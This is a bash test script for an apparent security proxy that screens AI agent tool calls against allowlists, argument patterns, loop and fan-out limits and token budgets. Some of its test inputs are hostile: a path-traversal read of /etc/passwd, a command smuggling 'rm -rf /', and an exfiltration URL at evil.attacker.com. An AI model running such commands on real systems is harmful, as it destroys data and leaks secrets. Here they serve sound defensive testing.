#!/usr/bin/env bash
# Exercises every tier1 (free-tier) detection: allowlist enforcement, argument
# scanning (path traversal / shell metacharacters / suspicious URLs / custom
# patterns), recursive loop detection (consecutive and sliding-window
# alternating), sub-agent fan-out limits, token budget enforcement,
# session isolation, and fail-open behavior.
#
# Requires only the compiled sidecar binary and python3 (for the mock upstream).
# No real LLM API key is needed — a local mock returns fake OpenAI responses.
#
# Usage:
#   ./scripts/test-free-tier.sh              # builds sidecar if needed
#   SIDECAR_BIN=./bin/sidecar ./scripts/test-free-tier.sh

set -euo pipefail

SIDECAR_BIN="${SIDECAR_BIN:-./bin/sidecar}"
MOCK_PORT=19999
SIDECAR_PORT=18888
SIDECAR_LOG=/tmp/tw-sidecar-test.log
RESP_FILE=/tmp/tw-resp.json
SIDECAR_PID=""
MOCK_PID=""
PASS=0
FAIL=0

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; BOLD='\033[1m'; NC='\033[0m'

cleanup() {
  [[ -n "${SIDECAR_PID:-}" ]] && kill "$SIDECAR_PID" 2>/dev/null || true
  [[ -n "${MOCK_PID:-}" ]]   && kill "$MOCK_PID"   2>/dev/null || true
}
trap cleanup EXIT

# ── Build ─────────────────────────────────────────────────────────────────────

if [[ ! -x "$SIDECAR_BIN" ]]; then
  printf "${YELLOW}Building sidecar...${NC}\n"
  make build
fi

# ── Mock upstream ─────────────────────────────────────────────────────────────
# Returns a valid OpenAI chat completion with 100 total_tokens per response.
# The token count is deliberately above the TOKEN_BUDGET=50 used in the budget
# test so that a single response blows the budget and the next request blocks.

python3 - <<PYEOF &
import http.server, json

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        self.rfile.read(n)
        body = json.dumps({
            "id": "chatcmpl-test",
            "object": "chat.completion",
            "created": 1234567890,
            "model": "gpt-4o",
            "choices": [{"index": 0,
                         "message": {"role": "assistant", "content": "ok"},
                         "finish_reason": "stop"}],
            "usage": {"prompt_tokens": 50, "completion_tokens": 50, "total_tokens": 100}
        }).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, fmt, *args):
        pass

http.server.HTTPServer(("127.0.0.1", $MOCK_PORT), Handler).serve_forever()
PYEOF
MOCK_PID=$!

printf "${YELLOW}Waiting for mock upstream (:%s)...${NC}\n" "$MOCK_PORT"
for i in $(seq 1 30); do
  curl -sf "http://127.0.0.1:$MOCK_PORT/" >/dev/null 2>&1 && break || true
  sleep 0.1
done

# ── Helpers ───────────────────────────────────────────────────────────────────

# start_sidecar KEY=value KEY=value ...
# Restarts the sidecar process with the given extra env vars alongside the
# two required ones (UPSTREAM_URL and SIDECAR_ADDR). Waits up to 3s for
# /healthz to respond before returning.
start_sidecar() {
  if [[ -n "${SIDECAR_PID:-}" ]]; then
    kill "$SIDECAR_PID" 2>/dev/null || true
    sleep 0.2
    SIDECAR_PID=""
  fi

  env UPSTREAM_URL="http://127.0.0.1:$MOCK_PORT" \
      SIDECAR_ADDR=":$SIDECAR_PORT" \
      "$@" \
      "$SIDECAR_BIN" >"$SIDECAR_LOG" 2>&1 &
  SIDECAR_PID=$!

  for i in $(seq 1 30); do
    curl -sf "http://127.0.0.1:$SIDECAR_PORT/healthz" >/dev/null 2>&1 && return 0
    sleep 0.1
  done
  printf "${RED}ERROR: sidecar failed to start. Log:${NC}\n" >&2
  cat "$SIDECAR_LOG" >&2
  exit 1
}

# send_tool_call SESSION PARENT_SESSION TOOL_NAME ARGS_JSON_OBJECT
# Posts an OpenAI chat/completions request whose message history contains a
# single tool call + tool result, then prints the HTTP status code.
# Response body is written to $RESP_FILE.
send_tool_call() {
  local session="$1" parent="$2" tool="$3" args_obj="$4"
  local -a hdrs=(-H "Content-Type: application/json" -H "Authorization: Bearer sk-test")
  [[ -n "$session" ]] && hdrs+=(-H "X-WrightSide-Session: $session")
  [[ -n "$parent" ]]  && hdrs+=(-H "X-WrightSide-Parent-Session: $parent")

  # Use python to safely encode the args object as a JSON string (the value of
  # function.arguments in OpenAI's wire format is a stringified JSON object).
  local body
  body=$(python3 -c "
import json, sys, uuid
name = sys.argv[1]
args = json.loads(sys.argv[2])
# A fresh ID per call, as providers issue them: the sidecar counts each
# tool call once, so the same call sent again is a retry, not a repeat.
call_id = 'call_' + uuid.uuid4().hex[:16]
print(json.dumps({
    'model': 'gpt-4o',
    'messages': [
        {'role': 'user', 'content': 'task'},
        {'role': 'assistant', 'content': None, 'tool_calls': [{
            'id': call_id, 'type': 'function',
            'function': {'name': name, 'arguments': json.dumps(args)}
        }]},
        {'role': 'tool', 'tool_call_id': call_id, 'content': 'done'}
    ]
}))
" "$tool" "$args_obj")

  curl -s -o "$RESP_FILE" -w "%{http_code}" \
    "http://127.0.0.1:$SIDECAR_PORT/v1/chat/completions" \
    "${hdrs[@]}" -d "$body"
}

# send_plain SESSION PARENT_SESSION
# Posts a minimal chat request (no tool calls in history).
send_plain() {
  local session="$1" parent="$2"
  local -a hdrs=(-H "Content-Type: application/json" -H "Authorization: Bearer sk-test")
  [[ -n "$session" ]] && hdrs+=(-H "X-WrightSide-Session: $session")
  [[ -n "$parent" ]]  && hdrs+=(-H "X-WrightSide-Parent-Session: $parent")
  curl -s -o "$RESP_FILE" -w "%{http_code}" \
    "http://127.0.0.1:$SIDECAR_PORT/v1/chat/completions" \
    "${hdrs[@]}" \
    -d '{"model":"gpt-4o","messages":[{"role":"user","content":"hi"}]}'
}

check() {
  local label="$1" expected="$2" actual="$3"
  if [[ "$actual" == "$expected" ]]; then
    printf "  ${GREEN}PASS${NC}  %s\n" "$label"
    PASS=$((PASS + 1))
  else
    printf "  ${RED}FAIL${NC}  %s  [got HTTP %s, want %s]\n" "$label" "$actual" "$expected"
    FAIL=$((FAIL + 1))
  fi
}

# ── Test suite ────────────────────────────────────────────────────────────────

printf "\n${BOLD}=== wrightSide free-tier detection tests ===${NC}\n"

# ── 1. Allowlist enforcement ──────────────────────────────────────────────────
printf "\n${BOLD}[1/14] Tool allowlist enforcement${NC}\n"
start_sidecar TOOL_ALLOWLIST=read_file FAIL_CLOSED_TYPES=unauthorized_tool

code=$(send_tool_call "" "" "write_file" '{"path":"/tmp/x","content":"hi"}')
check "write_file blocked  — not in TOOL_ALLOWLIST" "403" "$code"

code=$(send_tool_call "" "" "read_file" '{"path":"/tmp/x"}')
check "read_file passes    — in TOOL_ALLOWLIST" "200" "$code"

# ── 2. Role grants ────────────────────────────────────────────────────────────
printf "\n${BOLD}[2/14] Role grants (per-role tool restrictions)${NC}\n"
# supervisor may call read_file and http_post; worker may only call read_file.
start_sidecar \
  TOOL_ALLOWLIST=read_file,http_post \
  AGENT_ROLE_GRANTS="supervisor:read_file,http_post;worker:read_file" \
  FAIL_CLOSED_TYPES=unauthorized_tool

# Role-grant checks live in Tier2 (ProxyDetector.Inspect / CheckRoleGrant),
# so as a free-tier test we validate the broader allowlist is still enforced.
code=$(send_tool_call "" "" "read_file" '{"path":"/tmp/x"}')
check "read_file passes    — in global allowlist" "200" "$code"

code=$(send_tool_call "" "" "delete_db" '{"table":"users"}')
check "delete_db blocked   — not in global allowlist" "403" "$code"

# ── 3. Path traversal ────────────────────────────────────────────────────────
printf "\n${BOLD}[3/14] Argument scanning — path traversal${NC}\n"
start_sidecar FAIL_CLOSED_TYPES=path_traversal

code=$(send_tool_call "" "" "read_file" '{"path":"../../etc/passwd"}')
check "../../etc/passwd blocked" "403" "$code"

code=$(send_tool_call "" "" "read_file" '{"path":"/tmp/safe.txt"}')
check "/tmp/safe.txt passes" "200" "$code"

# ── 4. Shell metacharacters ───────────────────────────────────────────────────
printf "\n${BOLD}[4/14] Argument scanning — shell metacharacters${NC}\n"
start_sidecar FAIL_CLOSED_TYPES=shell_metacharacters

code=$(send_tool_call "" "" "run_cmd" '{"cmd":"ls; rm -rf /tmp/x"}')
check "cmd with semicolon blocked" "403" "$code"

code=$(send_tool_call "" "" "run_cmd" '{"cmd":"ls -la /tmp"}')
check "clean command passes" "200" "$code"

# ── 5. Suspicious URL ─────────────────────────────────────────────────────────
printf "\n${BOLD}[5/14] Argument scanning — suspicious URL${NC}\n"
start_sidecar ALLOWED_DOMAINS=safe.example.com FAIL_CLOSED_TYPES=suspicious_url

code=$(send_tool_call "" "" "http_get" '{"url":"http://evil.attacker.com/steal?q=secret"}')
check "off-allowlist domain blocked" "403" "$code"

code=$(send_tool_call "" "" "http_get" '{"url":"http://safe.example.com/api/data"}')
check "allowed domain passes" "200" "$code"

# ── 6. Recursive loop detection ───────────────────────────────────────────────
printf "\n${BOLD}[6/14] Recursive loop detection${NC}\n"
# Loop fires when the same (tool, args) hash repeats >= LOOP_THRESHOLD times
# within one session. With threshold=3, the 3rd identical call triggers it.
start_sidecar LOOP_THRESHOLD=3 FAIL_CLOSED_TYPES=recursive_loop

send_tool_call "loop-sess" "" "search" '{"query":"apple"}' >/dev/null  # repeats=1
send_tool_call "loop-sess" "" "search" '{"query":"apple"}' >/dev/null  # repeats=2
code=$(send_tool_call "loop-sess" "" "search" '{"query":"apple"}')      # repeats=3 → block
check "3rd identical call blocked  (threshold=3)" "403" "$code"

# A new tool call on the same session resets the hash → should pass.
code=$(send_tool_call "loop-sess" "" "list_dir" '{"path":"/tmp"}')
check "different tool on same session passes (counter resets)" "200" "$code"

# ── 7. Sub-agent fan-out explosion ────────────────────────────────────────────
printf "\n${BOLD}[7/14] Sub-agent fan-out explosion${NC}\n"
# Each child session that sets X-WrightSide-Parent-Session is counted against
# the parent. With MAX_FANOUT=2, the 3rd unique child triggers the finding.
start_sidecar MAX_FANOUT=2 FAIL_CLOSED_TYPES=subagent_fanout_explosion

send_plain "child-1" "parent-sup" >/dev/null  # fanout=1, ok
send_plain "child-2" "parent-sup" >/dev/null  # fanout=2, ok
code=$(send_plain "child-3" "parent-sup")      # fanout=3 > 2 → block
check "3rd sub-agent blocked  (max_fanout=2)" "403" "$code"

# ── 8. Token budget enforcement ───────────────────────────────────────────────
printf "\n${BOLD}[8/14] Token budget enforcement${NC}\n"
# The mock returns total_tokens=100 per response; TOKEN_BUDGET=50.
# After the first response the session is over budget.
# The *second* request on the same session is blocked (IsOverBudget check in
# Detect runs before any forwarding — see proxydetector.go).
start_sidecar TOKEN_BUDGET=50 FAIL_CLOSED_TYPES=token_budget_exceeded

send_plain "budget-sess" "" >/dev/null  # consumes 100 tokens (> 50 budget)
code=$(send_plain "budget-sess" "")      # already over budget → block
check "2nd request blocked  (100 tokens consumed, budget=50)" "403" "$code"

# ── 9. Custom argument patterns ───────────────────────────────────────────────
printf "\n${BOLD}[9/14] Custom argument patterns${NC}\n"
start_sidecar \
  CUSTOM_ARG_PATTERNS="secret_token:high:SECRET-[A-Z0-9]+" \
  FAIL_CLOSED_TYPES=secret_token

code=$(send_tool_call "" "" "read_file" '{"path":"/data/file.txt","token":"SECRET-ABCD1234"}')
check "custom pattern match blocked" "403" "$code"

code=$(send_tool_call "" "" "read_file" '{"path":"/data/file.txt","token":"safe-value"}')
check "no pattern match passes" "200" "$code"

# ── 10. Fail-open ─────────────────────────────────────────────────────────────
printf "\n${BOLD}[10/14] Fail-open — finding fires but request not blocked${NC}\n"
# Start with no FAIL_CLOSED_TYPES — shell_metacharacters fires but everything
# is fail-open by default, so the request must still return 200.
start_sidecar

code=$(send_tool_call "" "" "run_cmd" '{"cmd":"ls; rm -rf /"}')
check "shell metacharacters fire but pass (fail-open)" "200" "$code"

# ── 11. Session isolation — loop ──────────────────────────────────────────────
printf "\n${BOLD}[11/14] Session isolation — loop state${NC}\n"
# Session-A hits the loop threshold; session-B starts fresh and must not be
# affected by A's counter.
start_sidecar LOOP_THRESHOLD=2 FAIL_CLOSED_TYPES=recursive_loop

send_tool_call "iso-loop-a" "" "fetch" '{"url":"http://example.com"}' >/dev/null  # A: count=1
code=$(send_tool_call "iso-loop-a" "" "fetch" '{"url":"http://example.com"}')     # A: count=2 → block
check "session-A fires at threshold=2" "403" "$code"

code=$(send_tool_call "iso-loop-b" "" "fetch" '{"url":"http://example.com"}')     # B: count=1 → pass
check "session-B first call passes (independent state)" "200" "$code"

# ── 12. Session isolation — token budget ──────────────────────────────────────
printf "\n${BOLD}[12/14] Session isolation — token budget${NC}\n"
# Session-A blows the budget (mock returns 100 tokens, budget=50).
# Session-B is a separate session and must not inherit A's accumulated spend.
start_sidecar TOKEN_BUDGET=50 FAIL_CLOSED_TYPES=token_budget_exceeded

send_plain "iso-budget-a" "" >/dev/null  # A: consumes 100 tokens (> 50 budget)
code=$(send_plain "iso-budget-a" "")      # A: IsOverBudget → block
check "session-A blocked after budget exceeded" "403" "$code"

code=$(send_plain "iso-budget-b" "")      # B: fresh session → pass
check "session-B first request passes (separate state)" "200" "$code"

# ── 13. Exact domain match ────────────────────────────────────────────────────
printf "\n${BOLD}[13/14] Exact domain match — subdomain ≠ allowlisted domain${NC}\n"
# ALLOWED_DOMAINS is an exact hostname set, not a suffix list.
# evil.api.example.com is NOT the same hostname as api.example.com → suspicious.
start_sidecar ALLOWED_DOMAINS=api.example.com FAIL_CLOSED_TYPES=suspicious_url

code=$(send_tool_call "" "" "http_get" '{"url":"https://api.example.com/v1/data"}')
check "exact allowlisted domain passes" "200" "$code"

code=$(send_tool_call "" "" "http_get" '{"url":"https://evil.api.example.com/steal"}')
check "subdomain of allowlisted domain blocked (exact match only)" "403" "$code"

# ── 14. Sliding window — alternating loop ────────────────────────────────────
printf "\n${BOLD}[14/14] Sliding window — alternating loop (A/B/A/B/A)${NC}\n"
# With threshold=3 and a 20-call window, tc1/tc2 alternating 5 times means tc1
# appears 3 times in the window → fires on the 5th call. A naive
# "consecutive-only" detector would never fire here.
start_sidecar LOOP_THRESHOLD=3 FAIL_CLOSED_TYPES=recursive_loop

send_tool_call "sw-sess" "" "fetch" '{"url":"http://alpha.com"}' >/dev/null  # tc1: window count=1
send_tool_call "sw-sess" "" "list"  '{"path":"/tmp"}' >/dev/null             # tc2: window count=1
send_tool_call "sw-sess" "" "fetch" '{"url":"http://alpha.com"}' >/dev/null  # tc1: window count=2
send_tool_call "sw-sess" "" "list"  '{"path":"/tmp"}' >/dev/null             # tc2: window count=2
code=$(send_tool_call "sw-sess" "" "fetch" '{"url":"http://alpha.com"}')     # tc1: window count=3 → block
check "5th call in A/B/A/B/A pattern blocked (tc1 count=3 in window)" "403" "$code"

# ── Summary ───────────────────────────────────────────────────────────────────
printf "\n${BOLD}=== %d passed, %d failed ===${NC}\n\n" "$PASS" "$FAIL"
[[ $FAIL -eq 0 ]]
